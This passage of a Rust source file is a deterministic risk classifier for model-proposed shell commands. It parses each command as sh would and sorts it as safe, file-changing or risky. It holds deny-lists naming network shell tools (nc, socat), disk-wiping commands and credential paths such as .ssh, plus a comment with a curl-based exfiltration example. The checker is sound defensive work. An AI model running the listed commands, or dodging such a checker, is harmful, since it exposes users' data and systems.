//! A deterministic risk label for a shell command, made before anything
//! runs it (ADR-0025, architecture §4.19). A model proposes commands; this
//! reads them as `sh -c` would (quotes, escapes, separators, pipes,
//! redirections, substitutions, globs) and says how far each could reach.
//! It never runs anything, and it's conservative: what it can't read, a
//! command it doesn't know, or an option it doesn't know on a command that
//! could misuse one, is Risky. Tools that can do both are read by allow-list
//! (the subcommands and options that only read), not by a list of bad ones.
//!
//! - **Safe:** only reads (`ls`, `du`, `grep`, `git status`).
//! - **Changes:** changes ordinary files or settings in ways the user can see
//!   and usually undo (`mv`, `mkdir`, `sed -i`, writing a file with `>`).
//! - **Risky:** deletes for good, runs as administrator, runs code it can't
//!   see into (`sh -c`, `eval`, a downloaded script), sends data out, writes
//!   to a device, the system, or a file that runs code or holds keys
//!   (`~/.bashrc`, `~/.config`, `~/.ssh`), or anything it can't read or
//!   doesn't know.
//!
//! It assumes the command runs under a non-interactive `sh -c` (no aliases,
//! no history expansion) from the user's home folder, which is how the ask
//! bar hands it to the Terminal.

/// How far a command could reach.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Risk {
    Safe,
    Changes,
    Risky,
}

impl Risk {
    /// The label the user sees.
    pub fn label(self) -> &'static str {
        match self {
            Risk::Safe => "Safe",
            Risk::Changes => "Changes files",
            Risk::Risky => "Risky",
        }
    }
}

/// A label and why, in plain words.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Verdict {
    pub risk: Risk,
    pub reason: String,
}

impl Verdict {
    fn new(risk: Risk, reason: impl Into<String>) -> Verdict {
        Verdict {
            risk,
            reason: reason.into(),
        }
    }

    /// The higher of the two; the first's reason on a tie.
    fn max(self, other: Verdict) -> Verdict {
        if other.risk > self.risk { other } else { self }
    }
}

fn safe() -> Verdict {
    Verdict::new(Risk::Safe, "it only reads")
}

fn changes(why: impl Into<String>) -> Verdict {
    Verdict::new(Risk::Changes, why)
}

fn risky(why: impl Into<String>) -> Verdict {
    Verdict::new(Risk::Risky, why)
}

/// Longest command read; longer is Risky.
pub const MAX_LEN: usize = 4096;
/// How deep substitutions may nest.
const MAX_DEPTH: usize = 4;
/// How many wrappers (`nice`, `env`, `find -exec`…) may nest.
const MAX_NEST: usize = 8;

/// One word as the shell would see it, quotes removed.
#[derive(Debug, Clone, PartialEq, Default)]
struct Word {
    text: String,
    /// Some of it is only filled in when it runs (`$VAR`, `$(…)`, backticks).
    expanded: bool,
    /// It holds an unquoted glob or brace (`*`, `?`, `[`, `{`), so it may
    /// stand for other names.
    pattern: bool,
}

#[derive(Debug, Clone, PartialEq)]
enum Token {
    Word(Word),
    /// `;` `&` `&&` `||` `|` `|&` or a newline.
    Sep,
    /// A redirection operator: `>`, `>>`, `<`, `<<`, `<<<`, `>&`, `&>`…
    Redir(String),
    /// `(` `)` `{` `}`: grouping and function bodies, which aren't checked.
    Group,
}

struct Lexed {
    tokens: Vec<Token>,
    /// What substitutions inside the command would run.
    inner: Vec<Verdict>,
}

/// The text of a `$(…)`, `<(…)` or `>(…)` from just after its `(`, up to the
/// matching `)`, and where reading goes on. Comments are skipped as the
/// shell skips them, so a `)` in one doesn't end it early.
fn until_close(chars: &[char], mut i: usize) -> Option<(String, usize)> {
    let mut depth = 1;
    let mut out = String::new();
    let mut quote: Option<char> = None;
    let mut prev = '(';
    while i < chars.len() {
        let c = chars[i];
        match (quote, c) {
            (Some(q), _) if c == q => quote = None,
            (Some('"'), '\\') if i + 1 < chars.len() => {
                out.push(c);
                out.push(chars[i + 1]);
                prev = 'x';
                i += 2;
                continue;
            }
            (Some(_), _) => {}
            (None, '\'' | '"') => quote = Some(c),
            (None, '\\') if i + 1 < chars.len() => {
                out.push(c);
                out.push(chars[i + 1]);
                prev = 'x';
                i += 2;
                continue;
            }
            (None, '#') if prev.is_whitespace() || matches!(prev, '(' | ';' | '&' | '|') => {
                while i < chars.len() && chars[i] != '\n' {
                    i += 1;
                }
                prev = ' ';
                continue;
            }
            (None, '(') => depth += 1,
            (None, ')') => {
                depth -= 1;
                if depth == 0 {
                    return Some((out, i + 1));
                }
            }
            _ => {}
        }
        out.push(c);
        prev = c;
        i += 1;
    }
    None
}

/// Reads the command as the shell would split it.
fn lex(command: &str, depth: usize) -> Result<Lexed, String> {
    let chars: Vec<char> = command.chars().collect();
    let mut tokens = Vec::new();
    let mut inner = Vec::new();
    let mut word = Word::default();
    let mut in_word = false;
    let mut i = 0;
    let sub = |text: &str, inner: &mut Vec<Verdict>| -> Result<(), String> {
        if depth >= MAX_DEPTH {
            return Err("its substitutions nest too deep to read".into());
        }
        inner.push(check_at(text, depth + 1));
        Ok(())
    };
    macro_rules! end_word {
        () => {
            if in_word {
                tokens.push(Token::Word(std::mem::take(&mut word)));
                in_word = false;
            }
        };
    }
    while i < chars.len() {
        let c = chars[i];
        let next = chars.get(i + 1).copied();
        match c {
            ' ' | '\t' => {
                end_word!();
                i += 1;
            }
            '\n' | ';' => {
                end_word!();
                tokens.push(Token::Sep);
                i += 1;
            }
            '#' if !in_word => {
                while i < chars.len() && chars[i] != '\n' {
                    i += 1;
                }
            }
            '&' | '|' => {
                if c == '&' && next == Some('>') {
                    end_word!();
                    let op = if chars.get(i + 2) == Some(&'>') {
                        i += 3;
                        "&>>"
                    } else {
                        i += 2;
                        "&>"
                    };
                    tokens.push(Token::Redir(op.into()));
                    continue;
                }
                end_word!();
                tokens.push(Token::Sep);
                i += if next == Some(c) || (c == '|' && next == Some('&')) {
                    2
                } else {
                    1
                };
            }
            '<' | '>' => {
                if next == Some('(') {
                    // Process substitution: what's inside runs.
                    let (text, at) = until_close(&chars, i + 2)
                        .ok_or("a process substitution is never closed")?;
                    sub(&text, &mut inner)?;
                    in_word = true;
                    word.expanded = true;
                    i = at;
                    continue;
                }
                // A word of digits right before is the descriptor: `2>`.
                if in_word
                    && !word.text.is_empty()
                    && word.text.chars().all(|d| d.is_ascii_digit())
                    && !word.expanded
                {
                    word = Word::default();
                    in_word = false;
                } else {
                    end_word!();
                }
                let mut op = String::from(c);
                i += 1;
                while let Some(&n) = chars.get(i) {
                    if matches!(n, '<' | '>' | '&' | '|') && op.len() < 3 {
                        op.push(n);
                        i += 1;
                    } else {
                        break;
                    }
                }
                tokens.push(Token::Redir(op));
            }
            // find's `{}` is a word.
            '{' if !in_word && next == Some('}') => {
                in_word = true;
                word.text.push_str("{}");
                i += 2;
            }
            '(' | ')' | '{' | '}' if !in_word => {
                tokens.push(Token::Group);
                i += 1;
            }
            '\'' => {
                in_word = true;
                i += 1;
                loop {
                    match chars.get(i) {
                        None => return Err("a quote is never closed".into()),
                        Some('\'') => break,
                        Some(&q) => word.text.push(q),
                    }
                    i += 1;
                }
                i += 1;
            }
            '"' => {
                in_word = true;
                i += 1;
                loop {
                    match chars.get(i) {
                        None => return Err("a quote is never closed".into()),
                        Some('"') => break,
                        Some('\\') => {
                            if let Some(&e) = chars.get(i + 1) {
                                if !matches!(e, '$' | '`' | '"' | '\\' | '\n') {
                                    word.text.push('\\');
                                }
                                word.text.push(e);
                                i += 1;
                            }
                        }
                        Some('$') if chars.get(i + 1) == Some(&'(') => {
                            let (text, at) = until_close(&chars, i + 2)
                                .ok_or("a $( substitution is never closed")?;
                            sub(&text, &mut inner)?;
                            word.expanded = true;
                            word.text.push_str("$(…)");
                            i = at;
                            continue;
                        }
                        Some('$') => {
                            word.expanded = true;
                            word.text.push('$');
                        }
                        Some('`') => {
                            let end = chars[i + 1..]
                                .iter()
                                .position(|&b| b == '`')
                                .ok_or("a backtick substitution is never closed")?;
                            let text: String = chars[i + 1..i + 1 + end].iter().collect();
                            sub(&text, &mut inner)?;
                            word.expanded = true;
                            i += end + 2;
                            continue;
                        }
                        Some(&q) => word.text.push(q),
                    }
                    i += 1;
                }
                i += 1;
            }
            '\\' => {
                in_word = true;
                match next {
                    Some('\n') => {}
                    Some(e) => word.text.push(e),
                    None => return Err("it ends in a lone backslash".into()),
                }
                i += 2;
            }
            '$' if next == Some('(') => {
                let (text, at) =
                    until_close(&chars, i + 2).ok_or("a $( substitution is never closed")?;
                sub(&text, &mut inner)?;
                in_word = true;
                word.expanded = true;
                word.text.push_str("$(…)");
                i = at;
            }
            '$' => {
                in_word = true;
                word.expanded = true;
                word.text.push('$');
                i += 1;
            }
            '`' => {
                let end = chars[i + 1..]
                    .iter()
                    .position(|&b| b == '`')
                    .ok_or("a backtick substitution is never closed")?;
                let text: String = chars[i + 1..i + 1 + end].iter().collect();
                sub(&text, &mut inner)?;
                in_word = true;
                word.expanded = true;
                i += end + 2;
            }
            c => {
                in_word = true;
                if matches!(c, '*' | '?' | '[' | '{') {
                    word.pattern = true;
                }
                word.text.push(c);
                i += 1;
            }
        }
    }
    // The last word, if the text ended inside one (no `end_word!`: nothing
    // reads `in_word` after this).
    if in_word {
        tokens.push(Token::Word(word));
    }
    Ok(Lexed { tokens, inner })
}

/// One command between separators: its words and its redirections.
#[derive(Default)]
struct Simple {
    words: Vec<Word>,
    redirs: Vec<(String, Option<Word>)>,
}

/// Commands that only read, with any arguments.
const SAFE: &[&str] = &[
    "ls",
    "cat",
    "head",
    "tail",
    "wc",
    "du",
    "df",
    "free",
    "uptime",
    "uname",
    "whoami",
    "id",
    "groups",
    "date",
    "cal",
    "pwd",
    "cd",
    "echo",
    "printf",
    "true",
    "false",
    "grep",
    "egrep",
    "fgrep",
    "stat",
    "file",
    "which",
    "type",
    "whereis",
    "ps",
    "top",
    "htop",
    "lsblk",
    "lscpu",
    "lsusb",
    "lspci",
    "lsmod",
    "ss",
    "ping",
    "hostname",
    "printenv",
    "realpath",
    "readlink",
    "basename",
    "dirname",
    "md5sum",
    "sha1sum",
    "sha256sum",
    "sha512sum",
    "b2sum",
    "cksum",
    "diff",
    "cmp",
    "comm",
    "column",
    "jq",
    "hexdump",
    "od",
    "strings",
    "nproc",
    "lsof",
    "pgrep",
    "cut",
    "tr",
    "fold",
    "fmt",
    "nl",
    "rev",
    "tac",
    "paste",
    "join",
    "expand",
    "unexpand",
    "seq",
    "yes",
    "sleep",
    "test",
    "[",
    "locale",
    "getent",
    "dig",
    "host",
    "nslookup",
    "tracepath",
    "fc-list",
    "sensors",
    "w",
    "who",
    "last",
    "zcat",
    "zgrep",
];

/// Commands that change files or settings in ways the user can see.
const CHANGES: &[&str] = &[
    "mv",
    "cp",
    "mkdir",
    "rmdir",
    "touch",
    "ln",
    "chmod",
    "chown",
    "chgrp",
    "tee",
    "unzip",
    "gzip",
    "gunzip",
    "xz",
    "unxz",
    "bzip2",
    "bunzip2",
    "7z",
    "xdg-open",
    "notify-send",
    "wl-copy",
    "install",
    "mktemp",
    "rename",
    "csplit",
    "patch",
    "trash",
    "trash-put",
];

/// Commands that are Risky whatever their arguments, and why.
const RISKY: &[(&str, &str)] = &[
    ("rm", "it deletes for good (nothing goes to the Trash)"),
    ("shred", "it destroys files for good"),
    ("truncate", "it cuts files short, and what's cut is gone"),
    ("dd", "it writes raw data, and can overwrite a whole disk"),
    ("mkfs", "it erases a disk"),
    ("fdisk", "it changes a disk's partitions"),
    ("sfdisk", "it changes a disk's partitions"),
    ("parted", "it changes a disk's partitions"),
    ("wipefs", "it erases a disk's signatures"),
    ("sudo", "it runs as administrator"),
    ("su", "it runs as another user"),
    ("doas", "it runs as administrator"),
    ("pkexec", "it runs as administrator"),
    ("run0", "it runs as administrator"),
    ("eval", "it runs text as a command, which can't be checked"),
    ("source", "it runs a script, which can't be checked"),
    (".", "it runs a script, which can't be checked"),
    ("exec", "it replaces the shell with another program"),
    ("sh", "it runs a script, which can't be checked"),
    ("bash", "it runs a script, which can't be checked"),
    ("zsh", "it runs a script, which can't be checked"),
    ("dash", "it runs a script, which can't be checked"),
    ("fish", "it runs a script, which can't be checked"),
    ("busybox", "it runs another command, which can't be checked"),
    ("watch", "it runs another command, which can't be checked"),
    ("python", "it runs a program, which can't be checked"),
    ("python3", "it runs a program, which can't be checked"),
    ("perl", "it runs a program, which can't be checked"),
    ("ruby", "it runs a program, which can't be checked"),
    ("node", "it runs a program, which can't be checked"),
    ("lua", "it runs a program, which can't be checked"),
    (
        "kill",
        "it stops programs, and unsaved work in them is lost",
    ),
    (
        "pkill",
        "it stops programs, and unsaved work in them is lost",
    ),
    (
        "killall",
        "it stops programs, and unsaved work in them is lost",
    ),
    ("reboot", "it restarts the computer"),
    ("shutdown", "it turns the computer off"),
    ("poweroff", "it turns the computer off"),
    ("halt", "it turns the computer off"),
    ("crontab", "it changes what runs on a schedule"),
    ("nc", "it opens network connections"),
    ("ncat", "it opens network connections"),
    ("socat", "it opens network connections"),
    ("scp", "it copies files to or from another computer"),
    ("sftp", "it copies files to or from another computer"),
    ("ssh", "it runs commands on another computer"),
    ("chattr", "it changes how the system protects files"),
    ("mount", "it changes what drives are attached"),
    ("umount", "it changes what drives are attached"),
    ("passwd", "it changes a password"),
    ("useradd", "it changes the computer's users"),
    ("userdel", "it changes the computer's users"),
    ("usermod", "it changes the computer's users"),
    ("iptables", "it changes the firewall"),
    ("nft", "it changes the firewall"),
    ("setenforce", "it changes the system's protection"),
    ("wx", "it changes Wixzel's own settings and permissions"),
    ("wx-sys", "it changes the system"),
];

/// Wrappers that run the rest of their words as a command: the short
/// options that take a value, the long ones (without dashes), and how many
/// words come between the options and the command. All of these stop
/// reading options at the first word that isn't one.
const WRAPPERS: &[(&str, &str, &[&str], usize)] = &[
    ("nice", "n", &["adjustment"], 0),
    ("nohup", "", &[], 0),
    ("time", "fo", &["format", "output"], 0),
    ("command", "", &[], 0),
    ("builtin", "", &[], 0),
    ("stdbuf", "ioe", &["input", "output", "error"], 0),
    (
        "ionice",
        "cnpPu",
        &["class", "classdata", "pid", "pgid", "uid"],
        0,
    ),
    ("setsid", "", &[], 0),
    ("timeout", "sk", &["signal", "kill-after"], 1),
    ("env", "uC", &["unset", "chdir"], 0),
    (
        "xargs",
        "nILPdsaE",
        &[
            "max-args",
            "max-procs",
            "delimiter",
            "arg-file",
            "max-chars",
            "process-slot-var",
        ],
        0,
    ),
];

/// A tool read by allow-list: options it may have anywhere, words naming
/// what it acts on, subcommands that only read, subcommands that change
/// settings, and what anything else could do.
struct Tool {
    name: &'static str,
    flags: &'static [&'static str],
    objects: &'static [&'static str],
    reads: &'static [&'static str],
    changes: &'static [&'static str],
    other: &'static str,
}

const TOOLS: &[Tool] = &[
    Tool {
        name: "systemctl",
        flags: &[
            "--user",
            "--system",
            "--no-pager",
            "-l",
            "--full",
            "--all",
            "-a",
            "-q",
            "--quiet",
            "--failed",
            "--type",
            "--state",
            "--no-legend",
        ],
        objects: &[],
        reads: &[
            "status",
            "show",
            "cat",
            "is-active",
            "is-enabled",
            "is-failed",
            "list-units",
            "list-unit-files",
            "list-timers",
            "list-sockets",
            "list-dependencies",
        ],
        changes: &[
            "start",
            "restart",
            "reload",
            "try-restart",
            "reload-or-restart",
        ],
        other: "it changes what the system runs",
    },
    Tool {
        name: "nmcli",
        flags: &["-t", "--terse", "-p", "--pretty", "--active"],
        objects: &[
            "general",
            "networking",
            "radio",
            "connection",
            "device",
            "wifi",
            "all",
            "wwan",
        ],
        reads: &["status", "show", "list", "connectivity", "permissions"],
        changes: &[],
        other: "it changes the network",
    },
    Tool {
        name: "ip",
        flags: &[
            "-4", "-6", "-br", "-brief", "--brief", "-c", "-color", "--color", "-s", "-stats",
            "-d", "-details", "-j", "-json", "-p", "-pretty",
        ],
        objects: &[
            "address", "addr", "a", "link", "l", "route", "r", "neigh", "n", "rule", "maddress",
        ],
        reads: &["show", "list", "ls"],
        changes: &[],
        other: "it changes the network",
    },
    Tool {
        name: "dnf",
        flags: &[
            "-q",
            "--quiet",
            "-C",
            "--cacheonly",
            "--installed",
            "--available",
            "--upgrades",
            "--extras",
            "--recent",
        ],
        objects: &[],
        reads: &[
            "list",
            "info",
            "search",
            "repolist",
            "provides",
            "repoquery",
            "check-update",
        ],
        changes: &[],
        other: "it installs or removes software",
    },
    Tool {
        name: "flatpak",
        flags: &["--user", "--system", "--app", "--runtime", "--columns"],
        objects: &[],
        reads: &[
            "list",
            "info",
            "search",
            "remotes",
            "remote-ls",
            "ps",
            "history",
        ],
        changes: &[],
        other: "it installs or removes software",
    },
    Tool {
        name: "hyprctl",
        flags: &["-j"],
        objects: &[],
        reads: &[
            "monitors",
            "clients",
            "workspaces",
            "activewindow",
            "activeworkspace",
            "devices",
            "version",
            "getoption",
            "layers",
            "binds",
            "cursorpos",
            "splash",
            "systeminfo",
            "instances",
            "animations",
            "globalshortcuts",
            "decorations",
            "rollinglog",
            "layouts",
            "workspacerules",
        ],
        changes: &[],
        other: "it can change the desktop or start programs",
    },
    Tool {
        name: "wpctl",
        flags: &[],
        objects: &[],
        reads: &["status", "get-volume", "inspect"],
        changes: &["set-volume", "set-mute", "set-default", "clear-default"],
        other: "it changes the sound system in ways that can't be checked",
    },
    Tool {
        name: "pactl",
        flags: &[],
        objects: &[],
        reads: &[
            "list",
            "info",
            "stat",
            "get-default-sink",
            "get-default-source",
            "get-sink-volume",
            "get-source-volume",
            "get-sink-mute",
            "get-source-mute",
        ],
        changes: &[
            "set-sink-volume",
            "set-source-volume",
            "set-sink-mute",
            "set-source-mute",
            "set-default-sink",
            "set-default-source",
            "set-sink-port",
            "set-source-port",
            "set-card-profile",
        ],
        other: "it changes the sound system in ways that can't be checked",
    },
    Tool {
        name: "vcgencmd",
        flags: &[],
        objects: &[],
        reads: &[
            "measure_temp",
            "measure_volts",
            "measure_clock",
            "get_throttled",
            "get_mem",
            "version",
            "get_config",
            "codec_enabled",
            "get_camera",
            "commands",
            "get_lcd_info",
            "pmic_read_adc",
        ],
        changes: &[],
        other: "it changes the hardware's settings",
    },
];

/// Commands that reach other computers: any part filled in when it runs
/// could carry data out (`curl "https://x/?$(cat key)"`).
const NETWORK: &[&str] = &[
    "curl",
    "wget",
    "ping",
    "dig",
    "host",
    "nslookup",
    "tracepath",
    "git",
    "rsync",
    "dnf",
    "flatpak",
    "nmcli",
];

/// Paths whose change reaches past ordinary files: the kernel and system,
/// and the files and folders in home that run code when you log in, set up
/// apps (Wixzel's own among them) or hold keys.
const TOUCHY: &[&str] = &[
    "/proc/",
    "/sys/",
    "/boot/",
    "/etc/",
    ".config",
    ".local",
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".bash_logout",
    ".profile",
    ".zshrc",
    ".zprofile",
    ".zshenv",
    ".xprofile",
    ".pam_environment",
    ".ssh",
    ".gnupg",
];

/// Whether a word names a device, the system, or a home file that runs
/// code or holds keys.
fn touchy(a: &str) -> bool {
    if let Some(at) = a.find("/dev/") {
        return !matches!(
            &a[at..],
            "/dev/null" | "/dev/stdout" | "/dev/stderr" | "/dev/stdin"
        );
    }
    TOUCHY.iter().any(|t| a.contains(t))
}

/// Whether a glob could stand for something touchy: an absolute one, a
/// brace, or one that can match hidden names (a part starting with `.`).
fn wide_pattern(a: &str) -> bool {
    a.starts_with('/')
        || a.contains('{')
        || a.split('/')
            .any(|p| p.starts_with('.') && p != "." && p != "..")
}

/// The program a command word runs. A path is allowed only into the
/// system's own program folders: `./ls` or `~/bin/cat` could be anything.
fn program(word: &str) -> Result<&str, Verdict> {
    if !word.contains('/') {
        return Ok(word);
    }
    for dir in ["/usr/bin/", "/bin/", "/usr/sbin/", "/sbin/"] {
        if let Some(n) = word.strip_prefix(dir)
            && !n.is_empty()
            && !n.contains('/')
            && n != "."
            && n != ".."
        {
            return Ok(n);
        }
    }
    Err(risky(format!(
        "it runs the program at {word}, which can't be checked"
    )))
}

/// Whether `a` is one of the long options `names` (without their dashes),
/// or an abbreviation getopt would take for one.
fn long_opt(a: &str, names: &[&str]) -> bool {
    let Some(l) = a.strip_prefix("--") else {
        return false;
    };
    let l = l.split('=').next().unwrap_or("");
    !l.is_empty() && names.iter().any(|n| n.starts_with(l))
}

/// Whether any single-dash word holds one of `letters`.
fn has_short(args: &[Word], letters: &str) -> bool {
    args.iter().any(|w| {
        w.text.len() > 1
            && w.text.starts_with('-')
            && !w.text.starts_with("--")
            && w.text[1..].chars().any(|c| letters.contains(c))
    })
}

/// Whether option word `a` (starting with `-`) takes the next word as its
/// value, getopt-style: a long option named exactly or abbreviated, with no
/// `=`; or a cluster of short ones ending in one that takes a value.
fn takes_value(a: &str, short: &str, long: &[&str]) -> bool {
    if let Some(l) = a.strip_prefix("--") {
        return !l.is_empty() && !l.contains('=') && long.iter().any(|o| o.starts_with(l));
    }
    let letters = &a[1..];
    for (i, c) in letters.char_indices() {
        if short.contains(c) {
            return i + c.len_utf8() == letters.len();
        }
    }
    false
}

fn is_assignment(word: &str) -> bool {
    match word.split_once('=') {
        Some((name, _)) => {
            !name.is_empty()
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                && !name.starts_with(|c: char| c.is_ascii_digit())
        }
        None => false,
    }
}

const ASSIGNS: &str = "it sets a variable, which can change what commands do";

/// The verdict for one command's words.
fn classify(words: &[Word], nest: usize) -> Verdict {
    let Some((first, args)) = words.split_first() else {
        return safe();
    };
    if nest > MAX_NEST {
        return risky("it wraps commands too many times to check");
    }
    if first.expanded || first.pattern {
        return risky("which command runs is only decided when it runs");
    }
    let name = match program(&first.text) {
        Ok(n) => n,
        Err(v) => return v,
    };
    let v = by_name(name, args, nest);
    if NETWORK.contains(&name) && args.iter().any(|w| w.expanded) {
        return risky(format!(
            "{name} could send what's filled in when it runs to another computer"
        ));
    }
    if v.risk == Risk::Changes {
        for w in args {
            if touchy(&w.text) {
                return risky(format!(
                    "it changes {}, which reaches past ordinary files",
                    w.text
                ));
            }
            if w.expanded {
                return risky("where it makes changes is only decided when it runs");
            }
            if w.pattern && wide_pattern(&w.text) {
                return risky(format!("{} could stand for hidden or system files", w.text));
            }
        }
    }
    v
}

fn by_name(name: &str, args: &[Word], nest: usize) -> Verdict {
    if name.starts_with("mkfs.") {
        return risky("it erases a disk");
    }
    if let Some((_, why)) = RISKY.iter().find(|(n, _)| *n == name) {
        return risky(format!("{name}: {why}"));
    }
    if let Some(&(_, short, long, before)) = WRAPPERS.iter().find(|w| w.0 == name) {
        return wrapped(name, short, long, before, args, nest);
    }
    if let Some(t) = TOOLS.iter().find(|t| t.name == name) {
        return tool(t, args);
    }
    match name {
        "find" => return find(args, nest),
        "sed" => return sed(args),
        "curl" => return curl(args),
        "wget" => return wget(args),
        "git" => return git(args),
        "tar" => return tar(args),
        "rpm" => return rpm(args),
        "sort" => {
            return if has_short(args, "o") || args.iter().any(|w| long_opt(&w.text, &["output"])) {
                changes("sort -o writes a file")
            } else {
                safe()
            };
        }
        "awk" | "gawk" | "mawk" => {
            let runs = has_short(args, "fEli")
                || args.iter().any(|w| {
                    long_opt(&w.text, &["file", "exec", "load", "include"])
                        || ["system", "|", ">", "getline", "@load", "@include"]
                            .iter()
                            .any(|s| w.text.contains(s))
                });
            return if runs {
                risky("the awk program can run commands or write files")
            } else {
                safe()
            };
        }
        "chmod" | "chown" | "chgrp" => {
            return if has_short(args, "R") || args.iter().any(|w| long_opt(&w.text, &["recursive"]))
            {
                risky(format!("{name} -R changes everything under a folder"))
            } else {
                changes(format!("{name} changes who can use files"))
            };
        }
        "rsync" => {
            return if args.iter().any(|w| w.text.contains(':')) {
                risky("rsync copies to or from another computer")
            } else if args.iter().any(|w| {
                long_opt(&w.text, &["delete", "remove-source-files", "rsh"]) || w.text == "-e"
            }) || has_short(args, "e")
            {
                risky("rsync can delete files for good or run other programs")
            } else {
                changes("rsync copies files")
            };
        }
        "journalctl" => {
            let writes = args.iter().any(|w| {
                long_opt(
                    &w.text,
                    &[
                        "vacuum-size",
                        "vacuum-time",
                        "vacuum-files",
                        "rotate",
                        "flush",
                        "relinquish-var",
                        "sync",
                        "setup-keys",
                        "update-catalog",
                    ],
                )
            });
            return if writes {
                risky("it deletes or changes the system's logs")
            } else {
                safe()
            };
        }
        "man" => {
            let odd = args.iter().any(|w| {
                w.text.starts_with('-') && !matches!(w.text.as_str(), "-k" | "-f" | "-a" | "-w")
            });
            return if odd {
                risky("man options can choose a program to run")
            } else {
                safe()
            };
        }
        "less" | "more" => {
            return if args.iter().any(|w| w.text.starts_with('+')) {
                risky("it would run commands when it opens")
            } else {
                safe()
            };
        }
        "rg" => {
            return if args.iter().any(|w| w.text.starts_with("--pre")) {
                risky("rg --pre runs another program on each file")
            } else {
                safe()
            };
        }
        "bat" => {
            return if args.iter().any(|w| w.text.starts_with("--pager")) {
                risky("bat --pager runs another program")
            } else {
                safe()
            };
        }
        "fastfetch" => {
            return if args.is_empty() {
                safe()
            } else {
                risky("fastfetch options can run commands")
            };
        }
        "tree" => {
            return if has_short(args, "o") {
                changes("tree -o writes a file")
            } else {
                safe()
            };
        }
        "xxd" | "uniq" => {
            let files = args.iter().filter(|w| !w.text.starts_with('-')).count();
            return if files >= 2 {
                changes(format!("{name} writes its second file"))
            } else {
                safe()
            };
        }
        "zip" => {
            return if args
                .iter()
                .any(|w| w.text.contains("TT") || long_opt(&w.text, &["unzip-command"]))
            {
                risky("zip -TT runs another program")
            } else {
                changes("zip writes an archive")
            };
        }
        "split" => {
            return if args.iter().any(|w| long_opt(&w.text, &["filter"])) {
                risky("split --filter runs another program")
            } else {
                changes("split writes files")
            };
        }
        "ffmpeg" => {
            return if args.iter().any(|w| w.text.contains("://")) {
                risky("ffmpeg would send or fetch over the network")
            } else {
                changes("ffmpeg writes files")
            };
        }
        "convert" | "magick" => {
            return if args.iter().any(|w| w.text.contains('|')) {
                risky("it would run another program")
            } else {
                changes(format!("{name} writes files"))
            };
        }
        "gio" => {
            return match args.iter().find(|w| !w.text.starts_with('-')) {
                Some(w) if matches!(w.text.as_str(), "remove" | "rm") => {
                    risky("gio remove deletes for good")
                }
                Some(w) if matches!(w.text.as_str(), "list" | "info" | "cat" | "tree") => safe(),
                _ => changes("gio changes files"),
            };
        }
        _ => {}
    }
    if SAFE.contains(&name) {
        safe()
    } else if CHANGES.contains(&name) {
        changes(format!("{name} changes files"))
    } else {
        risky(format!(
            "{name} isn't a command the checker knows, so it can't say what it does"
        ))
    }
}

fn wrapped(
    name: &str,
    short: &str,
    long: &[&str],
    before: usize,
    args: &[Word],
    nest: usize,
) -> Verdict {
    let mut k = 0;
    while let Some(w) = args.get(k) {
        if w.expanded || w.pattern {
            return risky("which command it runs is only decided when it runs");
        }
        let a = w.text.as_str();
        if a == "--" {
            k += 1;
            break;
        }
        if !a.starts_with('-') || (a == "-" && name != "env") {
            break;
        }
        if name == "env"
            && ((!a.starts_with("--") && a.contains('S')) || long_opt(a, &["split-string"]))
        {
            return risky("env -S runs text as a command, which can't be checked");
        }
        k += if takes_value(a, short, long) { 2 } else { 1 };
    }
    if name == "env" && args.get(k).is_some_and(|w| is_assignment(&w.text)) {
        return risky(ASSIGNS);
    }
    k += before;
    let mut v = match args.get(k..) {
        None | Some([]) => safe(),
        Some(rest) => {
            let inner = classify(rest, nest + 1);
            if name == "xargs" && inner.risk == Risk::Changes {
                risky(format!(
                    "xargs runs it on whatever it's given, which can't be checked ahead: {}",
                    inner.reason
                ))
            } else {
                inner
            }
        }
    };
    let writes = match name {
        "time" => {
            has_short(&args[..k.min(args.len())], "o")
                || args[..k.min(args.len())]
                    .iter()
                    .any(|w| long_opt(&w.text, &["output"]))
        }
        "nohup" => true,
        _ => false,
    };
    if writes {
        v = v.max(changes(format!("{name} writes a file")));
    }
    v
}

fn tool(t: &Tool, args: &[Word]) -> Verdict {
    if let Some(w) = args.iter().find(|w| {
        w.text.starts_with('-') && !t.flags.contains(&w.text.split('=').next().unwrap_or(""))
    }) {
        return risky(format!(
            "{} {} isn't an option the checker knows, and {}",
            t.name, w.text, t.other
        ));
    }
    let sub = args
        .iter()
        .filter(|w| !w.text.starts_with('-'))
        .find(|w| w.expanded || !t.objects.contains(&w.text.as_str()));
    match sub {
        None => safe(),
        Some(w) if w.expanded || w.pattern => risky(t.other),
        Some(w) if t.reads.contains(&w.text.as_str()) => safe(),
        Some(w) if t.changes.contains(&w.text.as_str()) => {
            changes(format!("{} {} changes a setting", t.name, w.text))
        }
        Some(_) => risky(t.other),
    }
}

fn find(args: &[Word], nest: usize) -> Verdict {
    let mut v = safe();
    let mut i = 0;
    while i < args.len() {
        match args[i].text.as_str() {
            "-delete" => {
                v = v.max(risky("find -delete deletes for good"));
            }
            "-exec" | "-execdir" | "-ok" | "-okdir" => {
                let end = args[i + 1..]
                    .iter()
                    .position(|w| w.text == ";" || w.text == "+")
                    .map_or(args.len(), |p| i + 1 + p);
                let inner = classify(&args[i + 1..end], nest + 1);
                v = v.max(if inner.risk == Risk::Safe {
                    inner
                } else {
                    risky(format!(
                        "find runs it on every match, which can't be checked ahead: {}",
                        inner.reason
                    ))
                });
                i = end;
            }
            "-fprint" | "-fprint0" | "-fprintf" | "-fls" => {
                v = v.max(changes("find writes a file"));
            }
            _ => {}
        }
        i += 1;
    }
    v
}

/// sed: only `s`, `y` and the printing commands are allowed in its
/// script; `e` runs commands and `w`, `r` reach other files.
fn sed(args: &[Word]) -> Verdict {
    let mut scripts: Vec<&Word> = Vec::new();
    let mut plain: Vec<&Word> = Vec::new();
    let mut in_place = false;
    let mut k = 0;
    while k < args.len() {
        let w = &args[k];
        let a = w.text.as_str();
        k += 1;
        if a == "--" {
            plain.extend(&args[k..]);
            break;
        }
        if let Some(l) = a.strip_prefix("--") {
            let (n, val) = match l.split_once('=') {
                Some((n, v)) => (n, Some(v)),
                None => (l, None),
            };
            let is = |full: &str| !n.is_empty() && full.starts_with(n);
            if is("expression") {
                match val {
                    Some(_) => scripts.push(w),
                    None => match args.get(k) {
                        Some(s) => {
                            scripts.push(s);
                            k += 1;
                        }
                        None => return risky("sed has an option with nothing after it"),
                    },
                }
